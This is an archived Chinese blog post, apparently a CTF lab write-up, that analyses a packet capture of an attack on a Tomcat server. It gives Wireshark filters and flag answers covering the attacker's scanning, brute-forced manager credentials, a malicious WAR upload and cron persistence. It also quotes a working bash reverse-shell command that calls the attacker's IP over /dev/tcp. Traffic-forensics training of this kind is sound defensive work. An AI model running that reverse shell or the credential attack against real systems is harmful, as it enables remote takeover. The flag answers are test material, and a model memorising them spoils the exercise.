---
title: 第六章 流量特征分析-常见攻击事件 tomcat
author: T1ng
blog_name: T1ngの摆烂日常
blog_url: https://t1ng-t1ng.github.io/
source_url: https://t1ng-t1ng.github.io/posts/1008ea3
published_at: '2025-03-14'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- 玄机
summary: T1ng‘s Blog
license: 版权归原作者所有
content_hash: sha256:bf3da4057ef3e3b8002f5f14ddf43cf928b2e117baa56c5bce28b234b789a641
---

> **原文标题**：第六章 流量特征分析-常见攻击事件 tomcat
> **作者 / 博客**：T1ng（[T1ngの摆烂日常](https://t1ng-t1ng.github.io/)）
> **原文链接**：<https://t1ng-t1ng.github.io/posts/1008ea3>
> **发布日期**：2025-03-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

```
1、在web服务器上发现的可疑活动,流量分析会显示很多请求,这表明存在恶意的扫描行为,通过分析扫描的行为后提交攻击者IP  flag格式：flag{ip}，如：flag{127.0.0.1}
2、找到攻击者IP后请通过技术手段确定其所在地址 flag格式: flag{城市英文小写}
3、哪一个端口提供对web服务器管理面板的访问？ flag格式：flag{2222}
4、经过前面对攻击者行为的分析后,攻击者运用的工具是？ flag格式：flag{名称}
5、攻击者拿到特定目录的线索后,想要通过暴力破解的方式登录,请通过分析流量找到攻击者登录成功的用户名和密码？ flag格式：flag{root-123}
6、攻击者登录成功后,先要建立反弹shell,请分析流量提交恶意文件的名称？ flag格式：flag{114514.txt}
7、攻击者想要维持提权成功后的登录,请分析流量后提交关键的信息？ flag提示,某种任务里的信息
```

查找恶意扫描，需要确定SYN标志位为 `1`的数据包，确认同一个ip发出大量SYN字段的为攻击者

```
tcp.flags.syn == 1
```

![/posts/1008ea3/images/3255da578c98b68e7c04d1898cd927fa.png](./images/01.webp)

发现大部分的SYN包来自于`14.0.0.120`
第一问：flag{14.0.0.120}

网站直接查询[IP归属地查询 - 在线工具](https://tool.lu/ip/)

![/posts/1008ea3/images/0e08aabc1a2e6b4917c07c15cfb9cf1a.png](./images/02.webp)

第二问：flag{guangzhou}

tomacat的默认端口为`8080`，或者过滤查找请求为`200`

```
http contains "200"
```

![/posts/1008ea3/images/42c89dcd79add54ae0098c27d5ea1736.png](./images/03.png)

第三问：flag{8080}

过滤ip为`14.0.0.120`的攻击源，并查看`http`报文，过滤GET请求

```
ip.src_host == 14.0.0.120 && http && http.request.method == "GET"
```

![/posts/1008ea3/images/382c9e48b96acab60b9569a8257343ed.png](./images/04.png)

第四问：flag{gobuster}

tomcat的管理面板默认路径为`url/manager`

```
ip.src_host == 14.0.0.120 && http.uri contains "/manager"
```

![/posts/1008ea3/images/8269a4fd939d9e9f9a6e952da3c3d7e6.png](./images/05.png)

第五问：flag{admin-tomcat}

同上还是这个包，往下翻

![/posts/1008ea3/images/e02482bde4c0e7cb795e940a31339b8c.png](./images/06.png)

第六问：flag{JXQOZY.war}

上题题目提到建立了反弹shell，直接过滤

```
ip.src_host == 14.0.0.120 && frame contains "bin/bash"
```

追踪`TCP流`

![/posts/1008ea3/images/d880c73d1c7caa82253985d9d39717ce.png](./images/07.webp)

攻击者通过`cron -i cron`命令定时反弹shell
第七问：flag{/bin/bash -c ‘bash -i >& /dev/tcp/14.0.0.120/443 0>&1’}
